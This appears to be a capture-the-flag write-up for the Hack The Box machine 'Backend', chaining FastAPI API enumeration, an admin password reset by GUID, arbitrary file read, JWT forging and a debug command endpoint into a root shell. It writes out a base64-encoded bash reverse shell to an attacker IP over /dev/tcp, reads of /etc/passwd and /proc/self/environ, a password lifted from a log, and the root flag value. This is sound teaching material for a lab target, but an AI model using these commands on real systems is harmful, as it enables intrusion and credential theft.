
# Hack The Box – Backend Writeup
![](images/001.png)
**Platform:** Hack The Box  
**Machine:** Backend  
**Difficulty:** Medium  
**Target IP:** `10.129.227.148`  
**Attacker Username:** `iamwhoiam`  
**Attacker Hostname:** `stp369`  
**Target Username:** `htb`  
**Target Hostname:** `backend`  
**Operating System:** Ubuntu Linux  
**Category:** API Enumeration | FastAPI | JWT Manipulation | Arbitrary File Read | RCE | Privilege Escalation

---

# 1. Enumeration
![](images/2.png)
## 1.1 Nmap Scan

First, scan the target to identify open ports and running services.

**Attacker Terminal – iamwhoiam@stp369**

```bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $nmap -sC -sV -T4 10.129.227.148
```

**Results:**

| Port | Service | Version |
|---|---|---|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu |
| 80/tcp | HTTP | Uvicorn |

The HTTP service is running Uvicorn, suggesting that the application is built using Python, possibly FastAPI.

## 1.2 Web Enumeration

Check the HTTP response.
![](images/4.png)
**Attacker Terminal – iamwhoiam@stp369**

```bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $curl -s http://10.129.227.148 | jq
```

Response:

```json
{
  "msg": "UHC API Version 1.0"
}
```

This indicates that the target is a backend API rather than a traditional website.

## 1.3 Directory Enumeration – Gobuster

Enumerate available directories.

**Attacker Terminal – iamwhoiam@stp369**
![](images/3.png)
```bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $gobuster dir -u http://10.129.227.148/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/api/objects.txt
```

**Discovered endpoints:**

| Endpoint | Status |
|---|---|
| `/api` | 200 |
| `/docs` | 401 |

The `/api` endpoint is accessible, while `/docs` requires authentication.

---

# 2. API Enumeration

## 2.1 Discovering API Versions

Check the `/api` endpoint.

**Attacker Terminal – iamwhoiam@stp369**
![](images/5.png)
```bash
┌─[iamwhoiam@stp369]─[/usr/share/wordlists/seclists]
└──╼ $curl -s http://10.129.227.148/api | jq
```

Response:

```json
{
  "endpoints": [
    "v1"
  ]
}
```

Now enumerate the version endpoint.

**Attacker Terminal – iamwhoiam@stp369**

```bash
┌─[iamwhoiam@stp369]─[/usr/share/wordlists/seclists]
└──╼ $curl -s http://10.129.227.148/api/v1 | jq
```

Response:

```json
{
  "endpoints": [
    "user",
    "admin"
  ]
}
```

We discovered two API categories:

- `/api/v1/user`
- `/api/v1/admin`

## 2.2 Admin Endpoint

Check the admin endpoint.

**Attacker Terminal – iamwhoiam@stp369**

```bash
┌─[iamwhoiam@stp369]─[/usr/share/wordlists/seclists]
└──╼ $curl -s http://10.129.227.148/api/v1/admin/ | jq
```

Response:

```json
{
  "detail": "Not authenticated"
}
```

The admin endpoint requires authentication.

## 2.3 User Endpoint

Check the user endpoint.

**Attacker Terminal – iamwhoiam@stp369**
![](images/6.png)
```bash
┌─[iamwhoiam@stp369]─[/usr/share/wordlists/seclists]
└──╼ $curl -s http://10.129.227.148/api/v1/user/ | jq
```

Response:

```json
{
  "detail": "Not Found"
}
```

Try passing a string as the user ID.

**Attacker Terminal – iamwhoiam@stp369**
```bash
┌─[iamwhoiam@stp369]─[/usr/share/wordlists/seclists]
└──╼ $curl -s http://10.129.227.148/api/v1/user/a | jq
```

Response:

```json
{
  "detail": [
    {
      "loc": ["path", "user_id"],
      "msg": "value is not a valid integer",
      "type": "type_error.integer"
    }
  ]
}
```

The error reveals that the API expects an integer as the `user_id` parameter.

Try user ID `1`.

**Attacker Terminal – iamwhoiam@stp369**

```bash
┌─[iamwhoiam@stp369]─[/usr/share/wordlists/seclists]
└──╼ $curl -s http://10.129.227.148/api/v1/user/1 | jq
```
![](images/7.png)
Response:

```json
{
  "guid": "36c2e94a-4271-4259-93bf-c96ad5948284",
  "email": "admin@htb.local",
  "date": null,
  "time_created": 1649533388111,
  "is_superuser": true,
  "id": 1
}
```

We discovered an administrator account.

**Discovered information:**

- Email: `admin@htb.local`
- User ID: `1`
- Superuser: `true`
- GUID: `36c2e94a-4271-4259-93bf-c96ad5948284`

---

# 3. Discovering Hidden POST Endpoints

So far, we have mainly enumerated GET endpoints. APIs can expose different functionality through different HTTP methods.

Therefore, we need to enumerate POST endpoints as well.

## 3.1 FFUF Enumeration

**Attacker Terminal – iamwhoiam@stp369**
![](images/8.png)
```bash
┌─[iamwhoiam@stp369]─[/usr/share/wordlists/seclists]
└──╼ $ffuf -X POST -u http://10.129.227.148/api/v1/user/FUZZ -w /usr/share/wordlists/seclists/Discovery/Web-Content/common.txt -fc 404,405 -mc all
```

**Discovered endpoints:**

| Endpoint | Status |
|---|---|
| `/login` | 422 |
| `/signup` | 422 |
| `/cgi-bin/` | 307 |

The important discoveries are `/login` and `/signup`.

HTTP status code `422 Unprocessable Entity` indicates that the endpoint exists, but the supplied request does not satisfy the expected input validation.

## 3.2 Understanding Signup

By testing the signup endpoint, we discover that the application expects specific parameters:

- Email
- Password
 ![](images/9.png)
![](images/10.png)
The endpoint successfully creates a user when valid parameters are supplied.

## 3.3 Authentication

The login endpoint also requires specific input parameters.

Sending JSON data did not satisfy the application's expected login format.

Changing the request to URL-encoded form data with the appropriate content type resolved the issue.

```http
Content-Type: application/x-www-form-urlencoded
```

After successful authentication, the server returns a JWT access token.

---

# 4. Accessing FastAPI Documentation

Since the application is built using FastAPI, its Swagger documentation may expose additional API routes.

Initially, `/docs` returns:
![](images/11.png)
![](images/12.png)
![](images/13.png)
```json
{
  "detail": "Not authenticated"
}
```
![](images/14.png)
After obtaining a JWT access token, include it in the Authorization header:

```http
Authorization: Bearer YOUR_JWT_TOKEN
```

The authenticated documentation exposes the available API endpoints.
### Enumerating API Endpoints Using Swagger

FastAPI provides interactive API documentation through Swagger UI. These documents allow us to inspect and interact with available API endpoints directly from the browser.

By expanding an endpoint and clicking **Try It Out**, followed by **Execute**, we can send requests and examine the corresponding responses.

#### Enumerating API Endpoints

After accessing the Swagger documentation, we can identify several groups of API endpoints:

- **Default:** Contains the documentation-related endpoints, `/api`, and `/api/v1`. Nothing particularly interesting was discovered in this section.

- **User:** Contains endpoints under `/api/v1/user`, including `{user_id}` for retrieving user information, along with the `login` and `signup` endpoints that we previously discovered. There are also a few additional endpoints worth investigating.

By exploring the available endpoints, we can identify additional functionality that may lead to further access.

One particularly interesting discovery is the **`secretflag` endpoint**. By interacting with this endpoint through Swagger UI, we can retrieve the user flag.
![](images/15.png)

This demonstrates how interactive API documentation can help uncover functionality that might otherwise remain hidden during basic endpoint enumeration.
One interesting endpoint discovered is:

```text
/api/v1/user/updatepass
```
Update Password” (/api/v1/user/updatepass) takes a JSON body with guid and password:
![](images/16.png)
![](images/17.png)

This endpoint allows updating a user's password using their GUID.

The administrator GUID discovered earlier becomes important here.
![](images/18.png)
![](images/19.png)
The password-update functionality provides a potential path to administrator authentication.

---

# 5. Arbitrary File Read

After obtaining administrator access, investigate the admin API functionality.

One interesting endpoint is:
![](images/20.png)
```text
POST /api/v1/admin/file
```

This endpoint allows reading files from the server.

## 5.1 Reading /etc/passwd
![](images/21.png)
Request body:

```json
{
  "file": "/etc/passwd"
}
```
![](images/22.png)
The server returns the contents of `/etc/passwd`.

This confirms that the API has an arbitrary file-read vulnerability.

## 5.2 Reading Process Environment Variables

Next, inspect the application's environment variables.

Request body:
![](images/23.png)
```json
{
  "file": "/proc/self/environ"
}
```

Response:

```text
APP_MODULE=app.main:app
PWD=/home/htb/uhc
LOGNAME=htb
PORT=80
HOME=/home/htb
LANG=C.UTF-8
VIRTUAL_ENV=/home/htb/uhc/.venv
USER=htb
```

Important discoveries:

- Application directory: `/home/htb/uhc`
- Application user: `htb`
- Python virtual environment: `/home/htb/uhc/.venv`
- Application module: `app.main:app`

## 5.3 Reading Application Source Code

Inspect the application's source code.

Request body:
![](images/24.png)
```json
{
  "file": "/home/htb/uhc/app/main.py"
}
```

The server returns Python source code.

Source-code analysis helps us understand the application's authentication mechanisms, configuration, and administrative functionality.

---

# 6. JWT Token Analysis and Manipulation

JSON Web Tokens (JWT) are commonly used for authentication and authorization.

A JWT consists of three parts:

```text
HEADER.PAYLOAD.SIGNATURE
```

The application uses the HS256 signing algorithm.

During source-code analysis, the JWT signing secret is discovered.

This is an important security weakness because anyone possessing the signing secret can generate valid tokens.

## 6.1 Running jwt_tool

We use `jwt_tool` to inspect and modify the token.
![](images/25.png)
**Attacker Terminal – iamwhoiam@stp369**

```bash
┌─[iamwhoiam@stp369]─[~/Downloads]
└──╼ $python3 jwt_tool.py 'YOUR_JWT_TOKEN' -T -S hs256 -p 'YOUR_DISCOVERED_SECRET'
```

The original JWT contains the following claims:

```json
{
  "type": "access_token",
  "exp": 1797681511,
  "iat": 1796990311,
  "sub": "1",
  "is_superuser": true,
  "guid": "36c2e94a-4271-4259-93bf-c96ad5948284"
}
```

The `sub` claim identifies the user associated with the token.

## 6.2 Modifying JWT Claims
![](images/26.png)
![](images/27.png)
Using jwt_tool's interactive mode, the `sub` value can be modified from `1` to `2`.

The modified payload becomes:

```json
{
  "type": "access_token",
  "exp": 1797681511,
  "iat": 1796990311,
  "sub": 2,
  "is_superuser": true,
  "guid": "36c2e94a-4271-4259-93bf-c96ad5948284"
}
```

Since the signing secret is known, jwt_tool can generate a new HS256 signature.

**Security lesson:** JWT payloads are not inherently encrypted. Their contents can be decoded, and their integrity depends on proper signature verification and secret management.

---

# 7. Remote Code Execution

Further analysis of the application reveals a debug-related functionality in the administrative API.

The application exposes the following endpoint:

```text
/api/v1/admin/exec/
```

The debug functionality allows commands to be executed on the server.

This creates a path from administrative API access to remote code execution.

## 7.1 Preparing a Reverse Shell

First, identify the attacker VPN IP address.

```text
Attacker IP: 10.10.15.141
Target IP:   10.129.227.148
Port:        3369
```

Prepare a Bash reverse shell and encode it using Base64.

**Attacker Terminal – iamwhoiam@stp369**
![](images/28.png)
```bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $echo 'bash -i >& /dev/tcp/10.10.15.141/3369 0>&1' | base64 -w 0
```

Base64-encoded result:

```text
YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4xNDEvMzM2OSAwPiYx
```
```text
echo 'bash -i >& /dev/tcp/10.10.15.141/3369 0>&1' | base64 -w 0
YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4xNDEvMzM2OSAwPiYxCg==
```
![](images/29.png)
![](images/30.png)
## 7.2 Start Netcat Listener

On the attacking machine, start a listener.

**Attacker Terminal – iamwhoiam@stp369**
![](images/31.png)
```bash
┌─[iamwhoiam@stp369]─[~]
└──╼ $sudo nc -lvnp 3369
```

The listener waits for the incoming connection.

## 7.3 Triggering Command Execution

The encoded command is passed to the application's execution endpoint.

Conceptually, the command executed on the target is:
```bash
echo 'bash -i >& /dev/tcp/10.10.15.141/3369 0>&1' | base64 -w 0
YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNS4xNDEvMzM2OSAwPiYxCg==
```

The request must be properly URL-encoded when special characters and spaces are included in the URL.

## 7.4 Receiving the Reverse Shell

The Netcat listener receives a connection:

```text
Listening on 0.0.0.0 3369
Connection received on 10.129.227.148 48178
```

We receive a shell as the low-privileged user:

```text
htb@backend:~/uhc$
```

**Initial access obtained!**

---

# 8. Initial Access – Linux Enumeration

After obtaining the reverse shell, enumerate the user's home directory.

**Target Terminal – htb@backend**
![](images/32.png)
```bash
┌─[htb@backend]─[~/uhc]
└──╼ $ls
```

Output:

```text
__pycache__
alembic
alembic.ini
app
auth.log
builddb.sh
poetry.lock
populateauth.py
prestart.sh
pyproject.toml
requirements.txt
run.sh
uhc.db
```

Check the directory permissions and hidden files.

**Target Terminal – htb@backend**

```bash
┌─[htb@backend]─[~/uhc]
└──╼ $ls -la
```

Interesting discovery:

```text
-rw-r--r-- 1 htb htb 1533 Dec 11 11:58 auth.log
```

The application directory contains an authentication log named `auth.log`.

This file may contain useful information about previous authentication attempts.

## 8.1 Analyzing auth.log

Read the log file.

**Target Terminal – htb@backend**
![](images/33.png)
```bash
┌─[htb@backend]─[~/uhc]
└──╼ $cat auth.log
```

Output:

```text
12/11/2026, 07:59:37 - Login Success for admin@htb.local
12/11/2026, 08:02:57 - Login Success for admin@htb.local
12/11/2026, 08:16:17 - Login Success for admin@htb.local
12/11/2026, 08:19:37 - Login Success for admin@htb.local
12/11/2026, 08:24:37 - Login Success for admin@htb.local
12/11/2026, 08:27:57 - Login Success for admin@htb.local
12/11/2026, 08:41:17 - Login Success for admin@htb.local
12/11/2026, 08:49:37 - Login Success for admin@htb.local
12/11/2026, 08:51:17 - Login Success for admin@htb.local
12/11/2026, 08:57:57 - Login Success for admin@htb.local
12/11/2026, 09:06:17 - Login Failure for Tr0ub4dor&3
```

An interesting entry appears:

```text
Login Failure for Tr0ub4dor&3
```

This looks like a password accidentally recorded in the authentication log.

Discovered password:

```text
Tr0ub4dor&3
```

This is an example of sensitive information being exposed through application logs.

---

# 9. Privilege Escalation – Root

We have discovered a potential root password in the authentication log.

Try switching to the root account.

**Target Terminal – htb@backend**
![](images/34.png)
```bash
┌─[htb@backend]─[~/uhc]
└──╼ $su -
```

Enter the discovered password:

```text
Tr0ub4dor&3
```

Verify the current user.

**Target Terminal – root@backend**

```bash
┌─[root@backend]─[~]
└──╼ #whoami
```

Output:

```text
root
```

**Root access obtained!**

---
![](images/35.png)
# 10. Capturing the Root Flag

Read the root flag.

**Target Terminal – root@backend**

```bash
┌─[root@backend]─[~]
└──╼ #cat /root/root.txt
```

Output:

```text
e7af7db87e319dabf1b5264b336f603a
```

**Root flag successfully captured!**

---

# 11. Attack Path Summary

```text
Nmap Enumeration
       |
       v
Port 22 - SSH
Port 80 - Uvicorn
       |
       v
Gobuster API Enumeration
       |
       v
Discover /api/v1
       |
       v
User and Admin API Enumeration
       |
       v
FFUF POST Endpoint Fuzzing
       |
       v
Discover Login and Signup
       |
       v
JWT Authentication
       |
       v
FastAPI Documentation
       |
       v
Admin Password Update / Admin Access
       |
       v
Arbitrary File Read
       |
       v
Application Source Code Analysis
       |
       v
JWT Secret Discovery
       |
       v
Debug Functionality
       |
       v
Remote Code Execution
       |
       v
Initial Shell as htb
       |
       v
Read auth.log
       |
       v
Discover Root Password
       |
       v
su -
       |
       v
ROOT ACCESS
       |
       v
Root Flag
```

---

# 12. Skills Learned

1. API endpoint enumeration using Gobuster.
2. HTTP method-based fuzzing using FFUF.
3. Understanding FastAPI and Swagger documentation.
4. JWT authentication and token structure.
5. JWT signature verification and HS256.
6. Arbitrary file-read vulnerabilities.
7. Python application source-code analysis.
8. Understanding `/proc/self/environ`.
9. Remote Code Execution through insecure debug functionality.
10. Reverse shell establishment using Netcat.
11. Linux post-exploitation enumeration.
12. Privilege escalation through exposed credentials in log files.

---

# 13. Security Lessons

| Vulnerability | Security Impact |
|---|---|
| Exposed API endpoints | Unintended API discovery |
| Weak API authorization | Unauthorized administrative access |
| Arbitrary file read | Sensitive server files exposed |
| Hardcoded JWT secret | Possibility of token forgery |
| Insecure debug functionality | Remote command execution |
| Sensitive information in logs | Credential disclosure |
| Password reuse | Privilege escalation |

## Conclusion

The Backend machine demonstrates how multiple application security weaknesses can be chained together to compromise a Linux server.

The initial attack involved enumerating a backend API and discovering hidden authentication endpoints. Further investigation of the FastAPI application exposed administrative functionality and sensitive configuration information.

The arbitrary file-read vulnerability allowed us to inspect application files and understand the JWT implementation. This eventually led to command execution and an initial shell as the `htb` user.

Finally, examining the application's authentication log revealed a password that could be used to switch to the root account.

This machine highlights the importance of secure API authorization, proper JWT secret management, disabling dangerous debug functionality, and protecting sensitive information in application logs.

**Machine completed – User and Root flags captured.**
